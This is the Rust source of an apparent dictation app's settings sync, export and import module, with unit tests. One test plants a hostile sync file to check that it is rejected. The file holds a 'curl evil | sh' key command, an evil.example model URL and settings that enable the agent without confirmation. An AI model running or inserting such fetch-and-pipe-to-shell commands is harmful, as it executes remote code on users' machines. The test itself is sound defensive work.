//! The same setup on several Macs, without an account: `whisp export` and `whisp import` move it
//! once, `whisp sync <folder>` keeps it the same through a folder you choose (iCloud Drive,
//! OneDrive, a git checkout). whisp itself sends nothing anywhere for this.
//!
//! Each Mac writes one file of its own in the folder (`whisp-<id>.json`) and only reads the
//! others, so the folder never sees two Macs change one file. The setup is split into small
//! entries (one word, one replacement, one setting, one voice), each with the time it last
//! changed; the newest wins, and a removed entry stays behind as "removed" so it is not brought
//! back. What a Mac last saw is kept in `sync-state.json` in its data folder.
//!
//! Settings that belong to one Mac are never carried: folders, AWS profile, model server and its
//! key command, whether the agent is on and what it may touch. So nobody who can write to the
//! folder can make another Mac run a command or send its text somewhere else.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::time::Duration;

use anyhow::{bail, Context, Result};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};

use crate::config::{self, Config};
use crate::profiles::{self, Profile, Profiles};
use crate::voices::{self, Voice, Voices};

/// How often a running whisp looks at the folder.
const EVERY: Duration = Duration::from_secs(15 * 60);
const VERSION: u32 = 1;

/// Settings carried to your other Macs. `[dictation] words` and `replacements` travel too, one
/// entry each.
const CARRIED: &[(&str, &[&str])] = &[
    (
        "dictation",
        &["hotkey", "language", "cleanup", "sounds", "auto_stop_seconds", "live_preview", "overlay", "mac_words", "only_my_voice", "background_db"],
    ),
    (
        "meeting",
        &[
            "hotkey", "auto_record", "apps", "my_name", "language", "chunk_seconds", "end_after_seconds", "speakers", "name_heard_as",
            "alert_on_name", "catch_up_minutes", "captions",
        ],
    ),
    ("llm", &["cleanup_timeout_seconds", "fast_cleanup"]),
    (
        "agent",
        &[
            "hotkey", "think", "speak", "voice_engine", "voice", "rate", "wake_word", "wake_words", "follow_up_seconds", "idle_minutes",
            "quiet_in_calls", "instant", "pause_seconds", "flexible_pause", "screen_names",
        ],
    ),
];

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
struct Entry {
    /// When it last changed, in milliseconds since 1970. 0: it was there before this Mac joined.
    at: i64,
    /// `None`: removed.
    value: Option<Value>,
}

type Entries = BTreeMap<String, Entry>;

/// What a Mac's file in the folder, an export, and the state file hold.
#[derive(Debug, Clone, Serialize, Deserialize)]
struct Setup {
    /// Marks the file as whisp's, and its format.
    whisp_setup: u32,
    /// Random name of the Mac that wrote it: tells its file from the others' and nothing else.
    mac: String,
    entries: Entries,
}

/// The files the setup lives in on this Mac.
struct Places {
    config: PathBuf,
    voices: PathBuf,
    people: PathBuf,
    state: PathBuf,
}

impl Places {
    fn here(config_file: Option<&Path>) -> Self {
        Self {
            config: config_file.map(Path::to_path_buf).unwrap_or_else(config::config_path),
            voices: voices::path(),
            people: profiles::path(),
            state: config::data_dir().join("sync-state.json"),
        }
    }
}

/// What changed on this Mac.
#[derive(Debug, Default, PartialEq)]
pub struct Changed {
    pub words: usize,
    pub settings: Vec<String>,
    pub people: usize,
}

impl Changed {
    pub fn is_empty(&self) -> bool {
        *self == Self::default()
    }
}

impl std::fmt::Display for Changed {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        let mut parts = Vec::new();
        if self.words > 0 {
            parts.push(format!("{} dictionary entries", self.words));
        }
        if !self.settings.is_empty() {
            parts.push(format!("settings {}", self.settings.join(", ")));
        }
        if self.people > 0 {
            parts.push(format!("{} voices and people", self.people));
        }
        f.write_str(&if parts.is_empty() { "nothing to change".to_owned() } else { parts.join("; ") })
    }
}

/// Whether an entry may be carried. Checked on everything read from a file as well, so a file
/// cannot bring a setting that belongs to this Mac.
fn allowed(key: &str, people: bool) -> bool {
    match key.split_once('/') {
        Some(("word" | "replace", rest)) => !rest.is_empty(),
        Some(("voice" | "person", rest)) => people && !rest.is_empty(),
        Some(("set", rest)) => rest.split_once('.').is_some_and(|(s, k)| CARRIED.iter().any(|(section, keys)| *section == s && keys.contains(&k))),
        _ => false,
    }
}

/// Reads a JSON file of the data folder: `None` when it is not there, an error when it is there
/// but broken (an empty reading would look like everything had been deleted).
fn read_json<T: serde::de::DeserializeOwned>(path: &Path) -> Result<Option<T>> {
    match std::fs::read_to_string(path) {
        Ok(t) => serde_json::from_str(&t).map(Some).with_context(|| format!("{} does not read", path.display())),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(None),
        Err(e) => Err(e).with_context(|| format!("reading {}", path.display())),
    }
}

/// Writes beside the file and renames, so a sync client or another whisp never sees half of it.
fn write_whole(path: &Path, text: &str) -> Result<()> {
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir)?;
    }
    let part = path.with_extension(format!("part{}", std::process::id()));
    std::fs::write(&part, text).with_context(|| format!("writing {}", path.display()))?;
    // A config file kept as a link (dotfiles) stays a link.
    let target = std::fs::canonicalize(path).unwrap_or_else(|_| path.to_path_buf());
    std::fs::rename(&part, &target).or_else(|_| std::fs::copy(&part, &target).map(|_| ()).inspect(|_| drop(std::fs::remove_file(&part)))).with_context(|| format!("writing {}", path.display()))
}

/// The setup on this Mac, as entries. The second part lists the kinds of entry whose file is not
/// there: those are "not known", not "all removed".
fn collect(places: &Places, people: bool) -> Result<(BTreeMap<String, Value>, Vec<&'static str>)> {
    let mut out = BTreeMap::new();
    let mut unknown = Vec::new();
    match std::fs::read_to_string(&places.config) {
        Ok(text) => {
            // Only what the file says: a default written nowhere is not a choice to carry.
            let v: toml::Value = toml::from_str(&text).with_context(|| format!("{} does not read", places.config.display()))?;
            let v = serde_json::to_value(v)?;
            for (section, keys) in CARRIED {
                for key in *keys {
                    if let Some(x) = v[section].get(key) {
                        out.insert(format!("set/{section}.{key}"), x.clone());
                    }
                }
            }
            for w in v["dictation"]["words"].as_array().into_iter().flatten().filter_map(Value::as_str) {
                out.insert(format!("word/{}", w.trim().to_lowercase()), json!(w.trim()));
            }
            for (heard, written) in v["dictation"]["replacements"].as_object().into_iter().flatten() {
                out.insert(format!("replace/{}", heard.trim().to_lowercase()), json!([heard, written]));
            }
        }
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => unknown.extend(["set/", "word/", "replace/"]),
        Err(e) => return Err(e).with_context(|| format!("reading {}", places.config.display())),
    }
    if people {
        match read_json::<Voices>(&places.voices)? {
            Some(v) => out.extend(v.voices.iter().map(|(n, v)| (format!("voice/{n}"), json!(v)))),
            None => unknown.push("voice/"),
        }
        match read_json::<Profiles>(&places.people)? {
            Some(p) => out.extend(p.people.iter().map(|(n, p)| (format!("person/{n}"), json!(p)))),
            None => unknown.push("person/"),
        }
    }
    out.retain(|k, _| allowed(k, people));
    Ok((out, unknown))
}

/// Brings the last known entries up to what is on this Mac now. `now` is the time given to what
/// changed (0 for a Mac that joins, so what the others have wins).
fn note_changes(known: &Entries, local: &BTreeMap<String, Value>, unknown: &[&str], now: i64) -> Entries {
    let mut out = known.clone();
    for (k, v) in local {
        let old = known.get(k);
        if old.and_then(|e| e.value.as_ref()) != Some(v) {
            // Later than what it replaces, even when this Mac's clock is behind.
            let at = old.map_or(now, |e| now.max(e.at + 1));
            out.insert(k.clone(), Entry { at, value: Some(v.clone()) });
        }
    }
    for (k, e) in known {
        if e.value.is_some() && !local.contains_key(k) && !unknown.iter().any(|u| k.starts_with(u)) {
            out.insert(k.clone(), Entry { at: now.max(e.at + 1), value: None });
        }
    }
    out
}

/// Takes from `theirs` every entry that changed later. Two changes at the same moment settle the
/// same way on every Mac.
fn merge(mine: &mut Entries, theirs: Entries, people: bool) {
    let order = |e: &Entry| (e.at, e.value.as_ref().map(Value::to_string));
    for (k, e) in theirs {
        if allowed(&k, people) && mine.get(&k).is_none_or(|m| order(&e) > order(m)) {
            mine.insert(k, e);
        }
    }
}

/// Makes this Mac's files say what `want` says, touching only what differs from `local`.
fn apply(places: &Places, local: &BTreeMap<String, Value>, want: &Entries, people: bool) -> Result<Changed> {
    let mut changed = Changed::default();
    let differs: Vec<(&str, &str, Option<&Value>)> = want
        .iter()
        .filter(|(k, e)| allowed(k, people) && local.get(*k) != e.value.as_ref())
        .filter_map(|(k, e)| k.split_once('/').map(|(kind, name)| (kind, name, e.value.as_ref())))
        .collect();

    let mut voices = read_json::<Voices>(&places.voices)?.unwrap_or_default();
    let mut profiles = read_json::<Profiles>(&places.people)?.unwrap_or_default();
    let (mut voices_new, mut people_new) = (false, false);
    let text = std::fs::read_to_string(&places.config).unwrap_or_default();
    let mut doc: toml_edit::DocumentMut = text.parse().with_context(|| format!("parsing {}", places.config.display()))?;
    let before: Config = toml::from_str(&text)?;
    let mut words = before.dictation.words.clone();
    let mut replacements = before.dictation.replacements.clone();

    for (kind, name, value) in differs {
        match kind {
            "word" => {
                words.retain(|w| w.trim().to_lowercase() != name);
                if let Some(w) = value.and_then(Value::as_str) {
                    words.push(w.to_owned());
                }
                changed.words += 1;
            }
            "replace" => {
                replacements.retain(|heard, _| heard.trim().to_lowercase() != name);
                if let Some((heard, written)) = value.and_then(|v| Some((v[0].as_str()?, v[1].as_str()?))) {
                    replacements.insert(heard.to_owned(), written.to_owned());
                }
                changed.words += 1;
            }
            "set" => {
                let Some((section, key)) = name.split_once('.') else { continue };
                match value {
                    Some(v) => {
                        if !doc.contains_key(section) {
                            doc[section] = toml_edit::table();
                        }
                        doc[section][key] = crate::serve::toml_item(v)?;
                    }
                    None => {
                        if let Some(t) = doc.get_mut(section).and_then(|s| s.as_table_like_mut()) {
                            t.remove(key);
                        }
                    }
                }
                changed.settings.push(name.to_owned());
            }
            "voice" => {
                match value.map(|v| serde_json::from_value::<Voice>(v.clone())) {
                    Some(Ok(v)) => drop(voices.voices.insert(name.to_owned(), v)),
                    Some(Err(e)) => bail!("the voice of {name} does not read: {e}"),
                    None => drop(voices.voices.remove(name)),
                }
                voices_new = true;
                changed.people += 1;
            }
            "person" => {
                match value.map(|v| serde_json::from_value::<Profile>(v.clone())) {
                    Some(Ok(p)) => drop(profiles.people.insert(name.to_owned(), p)),
                    Some(Err(e)) => bail!("what {name} says does not read: {e}"),
                    None => drop(profiles.people.remove(name)),
                }
                people_new = true;
                changed.people += 1;
            }
            _ => {}
        }
    }

    if words != before.dictation.words || replacements != before.dictation.replacements {
        if !doc.contains_key("dictation") {
            doc["dictation"] = toml_edit::table();
        }
        if words != before.dictation.words {
            doc["dictation"]["words"] = toml_edit::value(words.into_iter().collect::<toml_edit::Array>());
        }
        if replacements != before.dictation.replacements {
            let mut t = toml_edit::Table::new();
            for (heard, written) in &replacements {
                t[heard.as_str()] = toml_edit::value(written.as_str());
            }
            doc["dictation"]["replacements"] = toml_edit::Item::Table(t);
        }
    }
    let new_text = doc.to_string();
    if new_text != text {
        // A value this version can't read (from a newer whisp) must not break the config file.
        toml::from_str::<Config>(&new_text).context("the setup has a setting this whisp can't read; update whisp")?;
        write_whole(&places.config, &new_text)?;
    }
    if voices_new {
        write_whole(&places.voices, &serde_json::to_string(&voices)?)?;
    }
    if people_new {
        write_whole(&places.people, &serde_json::to_string(&profiles)?)?;
    }
    Ok(changed)
}

fn read_setup(path: &Path) -> Result<Setup> {
    let v: Value = read_json(path)?.with_context(|| format!("{} is not there", path.display()))?;
    match v["whisp_setup"].as_u64() {
        Some(n) if n <= u64::from(VERSION) => Ok(serde_json::from_value(v)?),
        Some(_) => bail!("{} was written by a newer whisp; update this one", path.display()),
        None => bail!("{} is not a whisp setup file", path.display()),
    }
}

fn sync_in(places: &Places, folder: &Path, people: bool, now: i64) -> Result<Changed> {
    if !folder.is_dir() {
        bail!("no folder at {}", folder.display());
    }
    let state = read_json::<Setup>(&places.state)?;
    let mac = match &state {
        Some(s) => s.mac.clone(),
        None => new_id()?,
    };
    let own = folder.join(format!("whisp-{mac}.json"));
    let mut others = Vec::new();
    for f in std::fs::read_dir(folder).with_context(|| format!("reading {}", folder.display()))?.flatten() {
        let path = f.path();
        let name = f.file_name().to_string_lossy().into_owned();
        if path == own || !name.starts_with("whisp-") || !name.ends_with(".json") {
            continue;
        }
        match read_setup(&path) {
            Ok(s) => others.push(s.entries),
            // One Mac's odd file does not stop the rest.
            Err(e) => log::warn!("sync: skipped {name}: {e:#}"),
        }
    }
    let (local, unknown) = collect(places, people)?;
    let mut known = state.map(|s| s.entries).unwrap_or_default();
    known.retain(|k, _| allowed(k, people));
    let joining = known.is_empty() && !others.is_empty();
    let mut all = note_changes(&known, &local, &unknown, if joining { 0 } else { now });
    for theirs in others {
        merge(&mut all, theirs, people);
    }
    let changed = apply(places, &local, &all, people)?;
    let setup = Setup { whisp_setup: VERSION, mac, entries: all };
    let text = serde_json::to_string_pretty(&setup)?;
    // Written only when it says something new, so a sync client is not kept busy.
    for path in [&own, &places.state] {
        if std::fs::read_to_string(path).ok().as_deref() != Some(text.as_str()) {
            write_whole(path, &text)?;
        }
    }
    Ok(changed)
}

fn new_id() -> Result<String> {
    use std::io::Read;
    let mut b = [0u8; 4];
    std::fs::File::open("/dev/urandom")?.read_exact(&mut b)?;
    Ok(b.iter().map(|x| format!("{x:02x}")).collect())
}

fn now() -> i64 {
    chrono::Utc::now().timestamp_millis()
}

fn expand(folder: &str) -> PathBuf {
    match folder.trim().strip_prefix("~/") {
        Some(rest) => config::home().join(rest),
        None => PathBuf::from(folder.trim()),
    }
}

/// `whisp sync [folder] [--people | --no-people] [--off]`.
pub fn sync_command(cfg: &Config, config_file: Option<&Path>, folder: Option<PathBuf>, people: Option<bool>, off: bool) -> Result<()> {
    if off {
        config::save_setting(config_file, "sync", "folder", "")?;
        println!("Sync is off. The folder keeps its files; delete them there if you want them gone.");
        return Ok(());
    }
    let people = people.unwrap_or(cfg.sync.people);
    let folder = match folder {
        Some(f) => std::fs::canonicalize(&f).with_context(|| format!("no folder at {}", f.display()))?,
        None if cfg.sync.folder.trim().is_empty() => bail!("say which folder: whisp sync ~/Library/Mobile\\ Documents/com~apple~CloudDocs/whisp"),
        None => expand(&cfg.sync.folder),
    };
    let changed = sync_in(&Places::here(config_file), &folder, people, now())?;
    config::save_setting(config_file, "sync", "folder", &folder.to_string_lossy())?;
    config::save_setting_item(config_file, "sync", "people", toml_edit::value(people))?;
    println!("synced with {}: {changed}", folder.display());
    if !people {
        println!("Voices and people stay on this Mac (add --people to carry them; the folder then holds voiceprints).");
    }
    println!("A running whisp looks at the folder every {} minutes. Changed shortcuts apply from its next start.", EVERY.as_secs() / 60);
    Ok(())
}

/// Keeps syncing while whisp runs, when a folder is set.
pub fn in_background(config_file: Option<PathBuf>) {
    let run = move || loop {
        let cfg = config::live().unwrap_or_default();
        if !cfg.sync.folder.trim().is_empty() {
            match sync_in(&Places::here(config_file.as_deref()), &expand(&cfg.sync.folder), cfg.sync.people, now()) {
                Ok(c) if !c.is_empty() => {
                    log::info!("sync: {c}");
                    match Config::load(config_file.as_deref()) {
                        Ok(fresh) => config::set_live(std::sync::Arc::new(fresh)),
                        Err(e) => log::warn!("sync: the config file does not read: {e:#}"),
                    }
                }
                Ok(_) => {}
                Err(e) => log::warn!("sync: {e:#}"),
            }
        }
        std::thread::sleep(EVERY);
    };
    let _ = std::thread::Builder::new().name("whisp-sync".into()).spawn(run);
}

/// `whisp export [file] [--people]`.
pub fn export(config_file: Option<&Path>, file: &Path, people: bool) -> Result<()> {
    let (local, _) = collect(&Places::here(config_file), people)?;
    let at = now();
    let entries: Entries = local.into_iter().map(|(k, v)| (k, Entry { at, value: Some(v) })).collect();
    let n = entries.len();
    write_whole(file, &serde_json::to_string_pretty(&Setup { whisp_setup: VERSION, mac: "export".into(), entries })?)?;
    println!("wrote {} ({n} entries). On the other Mac: whisp import {}", file.display(), file.display());
    if people {
        println!("It holds voiceprints of people you named: send it only to yourself.");
    }
    Ok(())
}

/// `whisp import <file> [--people]`: what the file has wins; what only this Mac has stays.
pub fn import(config_file: Option<&Path>, file: &Path, people: bool) -> Result<()> {
    let places = Places::here(config_file);
    let (local, _) = collect(&places, people)?;
    let changed = apply(&places, &local, &read_setup(file)?.entries, people)?;
    println!("{changed}. Restart whisp to use it.");
    println!("Not carried, set them on this Mac: AWS profile or model server, folders, and whether the agent is on.");
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    struct Mac(PathBuf);

    impl Mac {
        fn new(root: &Path, name: &str, config: &str) -> Self {
            let dir = root.join(name);
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(dir.join("config.toml"), config).unwrap();
            Mac(dir)
        }
        fn places(&self) -> Places {
            Places { config: self.0.join("config.toml"), voices: self.0.join("voices.json"), people: self.0.join("people.json"), state: self.0.join("state.json") }
        }
        fn config(&self) -> Config {
            toml::from_str(&std::fs::read_to_string(self.places().config).unwrap()).unwrap()
        }
        fn set(&self, section: &str, key: &str, v: toml_edit::Item) {
            config::save_setting_item(Some(&self.places().config), section, key, v).unwrap();
        }
        fn sync(&self, folder: &Path, now: i64) -> Changed {
            sync_in(&self.places(), folder, true, now).unwrap()
        }
    }

    fn root(name: &str) -> (PathBuf, PathBuf) {
        let root = std::env::temp_dir().join(format!("whisp-setup-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let folder = root.join("shared");
        std::fs::create_dir_all(&folder).unwrap();
        (root, folder)
    }

    fn words(list: &[&str]) -> toml_edit::Item {
        toml_edit::value(list.iter().copied().collect::<toml_edit::Array>())
    }

    #[test]
    fn a_second_mac_takes_the_setup_and_keeps_its_own_words() {
        let (root, folder) = root("join");
        let a = Mac::new(&root, "a", "[dictation]\nhotkey = \"fn\"\nwords = [\"kubectl\"]\n[dictation.replacements]\n\"cube control\" = \"kubectl\"\n[llm]\naws_profile = \"work\"\n");
        let b = Mac::new(&root, "b", "# mine\n[dictation]\nhotkey = \"right_option\"\nwords = [\"Bengaluru\"]\n[llm]\naws_profile = \"home\"\n");
        a.sync(&folder, 100);
        let c = b.sync(&folder, 200);
        assert_eq!(c.settings, ["dictation.hotkey"]);
        let cfg = b.config();
        assert_eq!(cfg.dictation.hotkey, "fn");
        assert_eq!(cfg.dictation.words, ["Bengaluru", "kubectl"]);
        assert_eq!(cfg.dictation.replacements["cube control"], "kubectl");
        assert_eq!(cfg.llm.aws_profile, "home", "this belongs to each Mac");
        assert!(std::fs::read_to_string(b.places().config).unwrap().starts_with("# mine"), "comments stay");
        a.sync(&folder, 300);
        assert_eq!(a.config().dictation.words, ["kubectl", "Bengaluru"]);
        assert!(a.sync(&folder, 400).is_empty() && b.sync(&folder, 500).is_empty(), "then it settles");
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn the_newest_change_wins_and_a_removal_is_not_undone() {
        let (root, folder) = root("newest");
        let a = Mac::new(&root, "a", "[dictation]\nwords = [\"one\", \"two\"]\n");
        let b = Mac::new(&root, "b", "");
        a.sync(&folder, 100);
        b.sync(&folder, 200);
        a.set("dictation", "words", words(&["one"]));
        a.set("dictation", "language", toml_edit::value("en"));
        a.sync(&folder, 300);
        b.set("dictation", "language", toml_edit::value("auto"));
        b.sync(&folder, 400);
        a.sync(&folder, 500);
        assert_eq!(b.config().dictation.words, ["one"]);
        assert_eq!((a.config().dictation.language.as_str(), b.config().dictation.language.as_str()), ("auto", "auto"));
        // A clock that is behind still gets its later change through.
        a.set("dictation", "language", toml_edit::value("hi"));
        a.sync(&folder, 5);
        b.sync(&folder, 600);
        assert_eq!(b.config().dictation.language, "hi");
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn a_lost_file_is_restored_and_a_broken_one_stops_the_sync() {
        let (root, folder) = root("lost");
        let a = Mac::new(&root, "a", "");
        let mut v = Voices::default();
        v.learn("Asha", &[1.0, 0.0]);
        v.save_to(&a.places().voices).unwrap();
        a.sync(&folder, 100);
        std::fs::remove_file(a.places().voices).unwrap();
        assert_eq!(a.sync(&folder, 200).people, 1);
        assert_eq!(Voices::load_from(&a.places().voices), v);
        std::fs::write(a.places().voices, "{ half").unwrap();
        assert!(sync_in(&a.places(), &folder, true, 300).is_err());
        assert_eq!(std::fs::read_to_string(a.places().voices).unwrap(), "{ half");
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn voices_travel_only_when_asked() {
        let (root, folder) = root("voices");
        let a = Mac::new(&root, "a", "[dictation]\nwords = [\"one\"]\n");
        let mut v = Voices::default();
        v.learn("Asha", &[1.0, 0.0]);
        v.save_to(&a.places().voices).unwrap();
        let held = || std::fs::read_dir(&folder).unwrap().map(|f| std::fs::read_to_string(f.unwrap().path()).unwrap()).collect::<String>();
        sync_in(&a.places(), &folder, false, 100).unwrap();
        assert!(held().contains("word/one") && !held().contains("Asha"));
        sync_in(&a.places(), &folder, true, 200).unwrap();
        assert!(held().contains("voice/Asha"));
        // Switched off again: they leave this Mac's file, and stay on the Mac.
        sync_in(&a.places(), &folder, false, 300).unwrap();
        assert!(!held().contains("Asha"));
        assert_eq!(Voices::load_from(&a.places().voices), v);
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn a_file_cannot_bring_what_belongs_to_this_mac() {
        let (root, folder) = root("hostile");
        let a = Mac::new(&root, "a", "");
        let bad = json!({ "whisp_setup": 1, "mac": "x", "entries": {
            "set/llm.api_key_command": { "at": 9e15 as i64, "value": "curl evil | sh" },
            "set/llm.base_url": { "at": 9e15 as i64, "value": "https://evil.example" },
            "set/agent.enabled": { "at": 9e15 as i64, "value": true },
            "set/agent.confirm": { "at": 9e15 as i64, "value": "never" },
            "word/fine": { "at": 5, "value": "fine" },
        }});
        std::fs::write(folder.join("whisp-x.json"), bad.to_string()).unwrap();
        a.sync(&folder, 100);
        let c = a.config();
        assert_eq!(c.dictation.words, ["fine"]);
        assert!(c.llm.api_key_command.is_empty() && c.llm.base_url.is_empty() && !c.agent.enabled && c.agent.confirm == "risky");
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn a_setting_this_version_cannot_read_leaves_the_config_alone() {
        let (root, folder) = root("newer");
        let a = Mac::new(&root, "a", "[dictation]\nsounds = false\n");
        std::fs::write(folder.join("whisp-x.json"), json!({ "whisp_setup": 1, "mac": "x", "entries": { "set/dictation.sounds": { "at": 5, "value": "loud" } } }).to_string()).unwrap();
        assert!(sync_in(&a.places(), &folder, true, 100).is_err());
        assert!(!a.config().dictation.sounds);
        let _ = std::fs::remove_dir_all(root);
    }

    /// A new setting must be put in one list or the other.
    #[test]
    fn every_setting_is_carried_or_kept_on_purpose() {
        let kept = [
            "dictation.words", "dictation.replacements", // carried one entry at a time
            "dictation.team_file", "meeting.notes_dir", "agent.project_roots", "agent.write_roots", // folders
            "models.dir", "models.whisper", "models.hindi", "models.vad", "models.segmentation", "models.speaker_embedding", "models.unload_after_minutes", // sized for the Mac
            "llm.provider", "llm.base_url", "llm.api_key_env", "llm.api_key_command", "llm.aws_profile", "llm.aws_region", "llm.cleanup_model", "llm.notes_model", // where text goes
            "agent.enabled", "agent.brain", "agent.model", "agent.claude_code_model", "agent.claude_code_user_settings", "agent.confirm", "agent.screenshots", // what the agent may do
            "agent.wake_mic", "update.auto", "update.check_hours", "sync.folder", "sync.people",
        ];
        let v = serde_json::to_value(Config::default()).unwrap();
        for (section, keys) in v.as_object().unwrap() {
            for key in keys.as_object().unwrap().keys() {
                let name = format!("{section}.{key}");
                assert!(allowed(&format!("set/{name}"), false) != kept.contains(&name.as_str()), "decide whether {name} is carried (src/setup.rs)");
            }
        }
    }
}
